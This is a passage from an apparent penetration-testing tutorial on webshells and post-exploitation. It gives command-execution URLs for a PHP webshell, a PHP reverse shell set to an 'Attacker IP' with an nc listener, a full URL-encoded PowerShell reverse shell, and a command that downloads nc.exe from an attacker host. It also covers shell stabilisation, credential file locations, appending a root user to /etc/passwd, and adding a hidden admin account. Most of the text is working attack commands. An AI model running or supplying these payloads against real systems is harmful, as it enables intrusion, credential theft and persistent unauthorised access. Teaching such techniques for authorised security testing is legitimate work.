✔️ **Displays the output on the webpage**

### **🔹 Example Usage**

Access the webshell in a browser:

```plaintext
http://target.com/webshell.php?cmd=whoami
```

✔️ Executes `whoami` and returns the username.

---

## **2️⃣ Webshells in Action**

Using a **basic webshell**, we can **run system commands**:

**🔹 Check network interfaces**

```plaintext
http://target.com/webshell.php?cmd=ifconfig
```

**🔹 List running processes**

```plaintext
http://target.com/webshell.php?cmd=ps aux
```

**🔹 Retrieve system information**

```plaintext
http://target.com/webshell.php?cmd=uname -a
```

---

## **3️⃣ Uploading and Using Webshells**

Kali Linux **includes pre-built webshells**:

```bash
ls /usr/share/webshells
```

✔️ **Example: PHP Reverse Shell**

```bash
cp /usr/share/webshells/php/php-reverse-shell.php shell.php
```

✔️ **Modify `shell.php` with your listener details**:

```php
$ip = "10.10.10.10"; // Attacker IP
$port = 4444; // Attacker listening port
```

✔️ **Start a listener on your machine**:

```bash
nc -lvnp 4444
```

✔️ **Execute the webshell**

```plaintext
http://target.com/shell.php
```

---

## **4️⃣ Webshells for Windows Targets**

If the **target is Windows**, use **PowerShell RCE**.

**🔹 URL-Encoded PowerShell Reverse Shell**

```powershell
powershell%20-c%20%22%24client%20%3D%20New-Object%20System.Net.Sockets.TCPClient%28%27<IP>%27%2C<PORT>%29%3B%24stream%20%3D%20%24client.GetStream%28%29%3B%5Bbyte%5B%5D%5D%24bytes%20%3D%200..65535%7C%25%7B0%7D%3Bwhile%28%28%24i%20%3D%20%24stream.Read%28%24bytes%2C%200%2C%20%24bytes.Length%29%29%20-ne%200%29%7B%3B%24data%20%3D%20%28New-Object%20-TypeName%20System.Text.ASCIIEncoding%29.GetString%28%24bytes%2C0%2C%20%24i%29%3B%24sendback%20%3D%20%28iex%20%24data%202%3E%261%20%7C%20Out-String%20%29%3B%24sendback2%20%3D%20%24sendback%20%2B%20%27PS%20%27%20%2B%20%28pwd%29.Path%20%2B%20%27%3E%20%27%3B%24sendbyte%20%3D%20%28%5Btext.encoding%5D%3A%3AASCII%29.GetBytes%28%24sendback2%29%3B%24stream.Write%28%24sendbyte%2C0%2C%24sendbyte.Length%29%3B%24stream.Flush%28%29%7D%3B%24client.Close%28%29%22
```

✔️ Use `Invoke-WebRequest` for file transfers:

```powershell
powershell -c "(New-Object Net.WebClient).DownloadFile('http://<IP>/nc.exe','C:\Users\Public\nc.exe')"
```

---

## **5️⃣ Summary Table**

|**Webshell Type**|**Usage**|
|---|---|
|**Basic PHP Webshell**|`http://target.com/webshell.php?cmd=whoami`|
|**PentestMonkey PHP Reverse Shell**|Upload and execute to get a reverse shell|
|**PowerShell RCE (Windows)**|Execute PowerShell reverse shell via URL|

---

## **📌 Key Takeaways**

✔️ **Webshells allow remote command execution via a webpage.**  
✔️ **They can be used for enumeration, persistence, and privilege escalation.**  
✔️ **Use a reverse shell for more interactive control.**

---

🚀 **Next, we’ll explore advanced webshell techniques and evasion strategies!**

---
# **12. Post-Shell Actions: What’s Next?**

---

## **🛠 Overview**

Getting **a shell** is just the beginning. **Most reverse/bind shells are unstable** and **lack full functionality**. The goal now is to:  
✔️ **Stabilize** the shell  
✔️ **Escalate privileges**  
✔️ **Find credentials** for more persistent access

---

## **1️⃣ Stabilizing the Shell**

**🔹 On Linux**  
Use a **TTY shell** for better functionality:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Then:

```bash
export TERM=xterm
stty raw -echo; fg
```

**🔹 On Windows**  
Use **PowerShell upgrade**:

```powershell
powershell -NoP -NonI -Exec Bypass -Command "Start-Process cmd -Verb runAs"
```

---

## **2️⃣ Finding Credentials**

Often, credentials are **stored in configuration files, databases, or memory**.

### **🔹 Linux Credential Locations**

|**File/Path**|**Contents**|
|---|---|
|`/home/<user>/.ssh/id_rsa`|SSH private key|
|`/etc/passwd` & `/etc/shadow`|User accounts and password hashes|
|`~/.bash_history`|History of executed commands|
|`/var/www/html/config.php`|Web application credentials|

Use `find` to search for **passwords**:

```bash
grep -r "password" /etc/
```

### **🔹 Windows Credential Locations**

|**File/Registry Path**|**Contents**|
|---|---|
|`C:\Users\<user>\AppData\Roaming`|App credentials|
|`C:\ProgramData\Microsoft\Windows\Start Menu\Programs`|Startup scripts|
|`C:\Windows\System32\config\SAM`|Local user hashes|
|`reg query HKLM\SYSTEM\CurrentControlSet\Services`|Stored service credentials|

---

## **3️⃣ Privilege Escalation**

### **🔹 On Linux**

**Check for sudo privileges**:

```bash
sudo -l
```

**Writable `/etc/passwd`**:

```bash
echo 'hacker:$6$xyz$abcdefghijklmnop:0:0::/root:/bin/bash' >> /etc/passwd
```

### **🔹 On Windows**

**Check running services**:

```powershell
Get-Service | Where-Object {$_.StartType -eq "Auto"}
```

**Create an admin user**:

```cmd
net user hacker P@ssw0rd /add
net localgroup administrators hacker /add
```

---

## **4️⃣ Moving to a Stable Access**

Once escalated, **switch to a more reliable access method**:

**✔️ On Linux**

- **SSH** (`ssh user@target`)
- **Cronjobs/Backdoors**

**✔️ On Windows**

- **RDP** (`mstsc /v:target`)
- **WinRM/PsExec**
- **Adding a persistent admin user**

---

## **📌 Key Takeaways**

✔️ **Reverse shells are unstable; escalate to a proper shell.**  
✔️ **Search for credentials in common locations.**  
✔️ **Privilege escalation is key to full system compromise.**  
✔️ **Use stable methods (SSH, RDP, WinRM) for persistence.**

---

🚀 **Next, we’ll explore privilege escalation techniques in depth!**


---
